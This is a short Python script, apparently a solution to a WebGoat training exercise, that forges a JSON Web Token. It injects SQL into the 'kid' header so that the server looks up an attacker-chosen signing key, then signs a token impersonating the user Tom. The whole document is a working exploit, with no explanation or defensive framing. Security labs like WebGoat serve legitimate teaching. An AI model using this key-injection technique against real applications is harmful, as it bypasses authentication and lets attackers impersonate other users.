#!/usr/bin/env python3
 
import jwt, base64
raw = b"A" * 32                        # відомий 32-байтний ключ (щоб не WeakKey)
b64 = base64.b64encode(raw).decode()   # його ж у base64 — це "поверне" SQL
kid = f"nonexistent' UNION SELECT '{b64}' FROM INFORMATION_SCHEMA.SYSTEM_USERS --"
payload = {"Email":"tom@webgoat.com","Role":["Cat"],"aud":"webgoat.org",
           "exp":1918905304,"iat":1524210904,"iss":"WebGoat Token Builder",
           "sub":"tom@webgoat.com","username":"Tom"}
print(jwt.encode(payload, raw, algorithm="HS256", headers={"kid": kid}))
